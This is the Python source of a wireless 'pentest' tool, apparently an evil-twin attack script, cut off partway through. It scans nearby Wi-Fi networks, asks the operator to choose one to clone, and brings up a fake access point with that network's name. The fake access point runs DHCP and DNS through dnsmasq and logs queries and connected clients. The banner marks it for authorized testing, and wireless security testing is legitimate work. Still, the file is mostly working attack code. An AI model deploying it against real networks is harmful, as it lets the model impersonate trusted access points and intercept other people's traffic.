#!/usr/bin/env python3

import subprocess
import time
import os
import sys
import re
import signal
from datetime import datetime
from scapy.all import sniff, ARP, Dot11, Dot11Beacon, Dot11Elt, RadioTap

# ===============================
# ██╗    ██╗███████╗██╗   ██╗██╗████████╗███████╗ ██████╗ 
# ██║    ██║██╔════╝██║   ██║██║╚══██╔══╝██╔════╝██╔════╝ 
# ██║ █╗ ██║███████╗██║   ██║██║   ██║   ███████╗███████╗
# ██║███╗██║╚════██║██║   ██║██║   ██║   ╚════██║██╔═══██╗
# ╚███╔███╔╝███████║╚██████╔╝██║   ██║   ███████║╚██████╔╝
#  ╚══╝╚══╝ ╚══════╝ ╚═════╝ ╚═╝   ╚═╝   ╚══════╝ ╚═════╝ 
#                                                           
# ===============================
# WiFi Pentest Tool v2.0
# Wsuits6 Wireless Security Testing
# ===============================

# ===========================
# COLORS
# ===========================
class Colors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKCYAN = '\033[96m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'

# ===========================
# CONFIGURATION
# ===========================
class Config:
    AP_INTERFACE = "wlan1"
    MONITOR_INTERFACE = "wlan1mon"
    CHANNEL = "6"
    PASSWORD = "TestLabPass"
    LOG_DIR = "wifi_pentest_logs"
    HOSTAPD_CONF = "hostapd.conf"
    DNSMASQ_CONF = "dnsmasq.conf"
    
# ===========================
# GLOBAL STATE
# ===========================
hostapd_process = None
dnsmasq_process = None
connected_clients = {}

# ===========================
# SIGNAL HANDLER (Cleanup)
# ===========================
def signal_handler(sig, frame):
    print(f"\n{Colors.WARNING}[!] Ctrl+C detected. Cleaning up...{Colors.ENDC}")
    cleanup()
    sys.exit(0)

signal.signal(signal.SIGINT, signal_handler)

# ===========================
# UTILITIES
# ===========================
def print_banner():
    banner = f"""
{Colors.OKGREEN}
██╗    ██╗██╗███████╗██╗    ██████╗ ███████╗███╗   ██╗████████╗███████╗███████╗████████╗
██║    ██║██║██╔════╝██║    ██╔══██╗██╔════╝████╗  ██║╚══██╔══╝██╔════╝██╔════╝╚══██╔══╝
██║ █╗ ██║██║█████╗  ██║    ██████╔╝█████╗  ██╔██╗ ██║   ██║   █████╗  ███████╗   ██║   
██║███╗██║██║██╔══╝  ██║    ██╔═══╝ ██╔══╝  ██║╚██╗██║   ██║   ██╔══╝  ╚════██║   ██║   
╚███╔███╔╝██║██║     ██║    ██║     ███████╗██║ ╚████║   ██║   ███████╗███████║   ██║   
 ╚══╝╚══╝ ╚═╝╚═╝     ╚═╝    ╚═╝     ╚══════╝╚═╝  ╚═══╝   ╚═╝   ╚══════╝╚══════╝   ╚═╝   
{Colors.ENDC}
{Colors.OKBLUE}                        WiFi Pentest Tool v2.0{Colors.ENDC}
{Colors.WARNING}                    FOR AUTHORIZED TESTING ONLY{Colors.ENDC}
"""
    print(banner)

def check_root():
    """Check if running as root"""
    if os.geteuid() != 0:
        print(f"{Colors.FAIL}[!] This script must be run as root!{Colors.ENDC}")
        print(f"{Colors.WARNING}[*] Try: sudo python3 {sys.argv[0]}{Colors.ENDC}")
        sys.exit(1)

def check_dependencies():
    """Check if required tools are installed"""
    dependencies = ['hostapd', 'dnsmasq', 'airmon-ng', 'iwconfig']
    missing = []
    
    for dep in dependencies:
        result = subprocess.run(f"which {dep}", shell=True, capture_output=True)
        if result.returncode != 0:
            missing.append(dep)
    
    if missing:
        print(f"{Colors.FAIL}[!] Missing dependencies: {', '.join(missing)}{Colors.ENDC}")
        print(f"{Colors.WARNING}[*] Install with: sudo apt install hostapd dnsmasq aircrack-ng{Colors.ENDC}")
        sys.exit(1)
    
    print(f"{Colors.OKGREEN}[+] All dependencies found!{Colors.ENDC}")

def setup_logging():
    """Create log directory"""
    if not os.path.exists(Config.LOG_DIR):
        os.makedirs(Config.LOG_DIR)
    timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
    log_file = os.path.join(Config.LOG_DIR, f"session_{timestamp}.log")
    return log_file

def log_message(message, log_file):
    """Log message to file"""
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(log_file, "a") as f:
        f.write(f"[{timestamp}] {message}\n")

# ===========================
# STEP 0: Interface Management
# ===========================
def list_interfaces():
    """List available wireless interfaces"""
    print(f"{Colors.OKBLUE}[*] Available wireless interfaces:{Colors.ENDC}")
    result = subprocess.run("iwconfig 2>&1 | grep -oP '^\\w+'", 
                          shell=True, capture_output=True, text=True)
    interfaces = [i for i in result.stdout.strip().split('\n') if i]
    
    if not interfaces:
        print(f"{Colors.FAIL}[!] No wireless interfaces found!{Colors.ENDC}")
        sys.exit(1)
    
    for idx, iface in enumerate(interfaces):
        print(f"{Colors.OKGREEN}  [{idx}] {iface}{Colors.ENDC}")
    
    choice = int(input(f"{Colors.OKCYAN}[?] Select interface (number): {Colors.ENDC}"))
    return interfaces[choice]

def enable_monitor_mode(interface):
    """Enable monitor mode on interface"""
    print(f"{Colors.OKBLUE}[*] Enabling monitor mode on {interface}...{Colors.ENDC}")
    
    # Kill interfering processes
    os.system("sudo airmon-ng check kill > /dev/null 2>&1")
    
    # Enable monitor mode
    result = subprocess.run(f"sudo airmon-ng start {interface}", 
                          shell=True, capture_output=True, text=True)
    
    # Find monitor interface name
    if "monitor mode enabled" in result.stdout.lower():
        # Usually wlan0 -> wlan0mon
        monitor_iface = interface + "mon"
        print(f"{Colors.OKGREEN}[+] Monitor mode enabled: {monitor_iface}{Colors.ENDC}")
        return monitor_iface
    else:
        print(f"{Colors.FAIL}[!] Failed to enable monitor mode{Colors.ENDC}")
        sys.exit(1)

def disable_monitor_mode(interface):
    """Disable monitor mode"""
    print(f"{Colors.OKBLUE}[*] Disabling monitor mode...{Colors.ENDC}")
    base_interface = interface.replace("mon", "")
    os.system(f"sudo airmon-ng stop {interface} > /dev/null 2>&1")
    os.system(f"sudo systemctl restart NetworkManager")
    print(f"{Colors.OKGREEN}[+] Monitor mode disabled{Colors.ENDC}")

# ===========================
# STEP 1: Network Scanning
# ===========================
def scan_networks_airodump(interface, duration=10):
    """Scan for networks using airodump-ng"""
    print(f"{Colors.OKBLUE}[*] Scanning networks for {duration} seconds...{Colors.ENDC}")
    
    output_file = "scan_results"
    cmd = f"sudo timeout {duration} airodump-ng {interface} -w {output_file} --output-format csv > /dev/null 2>&1"
    subprocess.run(cmd, shell=True)
    
    # Parse CSV results
    networks = []
    try:
        with open(f"{output_file}-01.csv", "r", encoding="utf-8", errors="ignore") as f:
            lines = f.readlines()
            
        for line in lines:
            if re.match(r'^([0-9A-F]{2}:){5}[0-9A-F]{2}', line):
                parts = line.split(',')
                if len(parts) >= 14:
                    bssid = parts[0].strip()
                    channel = parts[3].strip()
                    encryption = parts[5].strip()
                    power = parts[8].strip()
                    ssid = parts[13].strip()
                    
                    if ssid:  # Ignore hidden networks
                        networks.append({
                            'ssid': ssid,
                            'bssid': bssid,
                            'channel': channel,
                            'encryption': encryption,
                            'power': power
                        })
    except FileNotFoundError:
        print(f"{Colors.FAIL}[!] No scan results found{Colors.ENDC}")
        return []
    finally:
        # Cleanup scan files
        os.system(f"rm -f {output_file}*.csv {output_file}*.cap {output_file}*.kismet* > /dev/null 2>&1")
    
    return networks

def display_networks(networks):
    """Display scanned networks"""
    if not networks:
        print(f"{Colors.FAIL}[!] No networks found{Colors.ENDC}")
        return None
    
    print(f"\n{Colors.OKGREEN}[+] Found {len(networks)} networks:{Colors.ENDC}\n")
    print(f"{Colors.BOLD}{'#':<4} {'SSID':<32} {'BSSID':<18} {'CH':<4} {'PWR':<5} {'ENC':<10}{Colors.ENDC}")
    print("-" * 85)
    
    for idx, net in enumerate(networks):
        ssid = net['ssid'][:30] + '..' if len(net['ssid']) > 30 else net['ssid']
        print(f"{idx:<4} {ssid:<32} {net['bssid']:<18} {net['channel']:<4} {net['power']:<5} {net['encryption']:<10}")
    
    try:
        choice = int(input(f"\n{Colors.OKCYAN}[?] Select network to clone (number): {Colors.ENDC}"))
        if 0 <= choice < len(networks):
            return networks[choice]
        else:
            print(f"{Colors.FAIL}[!] Invalid selection{Colors.ENDC}")
            return None
    except (ValueError, KeyboardInterrupt):
        return None

# ===========================
# STEP 2: Prepare AP Interface
# ===========================
def prepare_ap_adapter(interface):
    """Prepare adapter for AP mode"""
    print(f"{Colors.OKBLUE}[*] Preparing {interface} for AP mode...{Colors.ENDC}")
    
    # Disable monitor mode if active
    if "mon" in interface:
        disable_monitor_mode(interface)
        interface = interface.replace("mon", "")
    
    # Stop NetworkManager
    os.system("sudo systemctl stop NetworkManager > /dev/null 2>&1")
    
    # Configure interface
    os.system(f"sudo ip link set {interface} down")
    os.system(f"sudo iw dev {interface} set type __ap")
    os.system(f"sudo ip link set {interface} up")
    os.system(f"sudo ip addr flush dev {interface}")
    os.system(f"sudo ip addr add 192.168.100.1/24 dev {interface}")
    
    time.sleep(2)
    print(f"{Colors.OKGREEN}[+] Interface prepared{Colors.ENDC}")
    return interface

# ===========================
# STEP 3: Create Configurations
# ===========================
def create_hostapd_config(interface, ssid, password, channel):
    """Create hostapd configuration file"""
    config_text = f"""interface={interface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=2
wpa_passphrase={password}
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
"""
    
    with open(Config.HOSTAPD_CONF, "w") as f:
        f.write(config_text)
    
    print(f"{Colors.OKGREEN}[+] hostapd configuration created{Colors.ENDC}")

def create_dnsmasq_config(interface):
    """Create dnsmasq configuration for DHCP"""
    config_text = f"""interface={interface}
dhcp-range=192.168.100.10,192.168.100.100,255.255.255.0,12h
dhcp-option=3,192.168.100.1
dhcp-option=6,192.168.100.1
server=8.8.8.8
log-queries
log-dhcp
listen-address=192.168.100.1
"""
    
    with open(Config.DNSMASQ_CONF, "w") as f:
        f.write(config_text)
    
    print(f"{Colors.OKGREEN}[+] dnsmasq configuration created{Colors.ENDC}")

# ===========================
# STEP 4: Start Services
# ===========================
def start_ap():
    """Start hostapd and dnsmasq"""
    global hostapd_process, dnsmasq_process
    
    print(f"{Colors.OKBLUE}[*] Starting fake AP...{Colors.ENDC}")
    
    # Start hostapd
    hostapd_process = subprocess.Popen(
        f"sudo hostapd {Config.HOSTAPD_CONF}",
        shell=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )
    time.sleep(3)
    
    if hostapd_process.poll() is not None:
        print(f"{Colors.FAIL}[!] hostapd failed to start{Colors.ENDC}")
        return False
    
    print(f"{Colors.OKGREEN}[+] hostapd started (PID: {hostapd_process.pid}){Colors.ENDC}")
    
    # Start dnsmasq
    dnsmasq_process = subprocess.Popen(
        f"sudo dnsmasq -C {Config.DNSMASQ_CONF} -d",
        shell=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )
    time.sleep(2)
    
    if dnsmasq_process.poll() is not None:
        print(f"{Colors.FAIL}[!] dnsmasq failed to start{Colors.ENDC}")
        return False
    
    print(f"{Colors.OKGREEN}[+] dnsmasq started (PID: {dnsmasq_process.pid}){Colors.ENDC}")
    print(f"{Colors.OKGREEN}[+] Fake AP is now broadcasting!{Colors.ENDC}")
    
    return True

# ===========================
# STEP 5: Monitor Connections
# ===========================
def monitor_connections(interface, log_file):
    """Monitor and log connected devices"""
    print(f"\n{Colors.OKBLUE}[*] Monitoring connections on {interface}...{Colors.ENDC}")
    pr
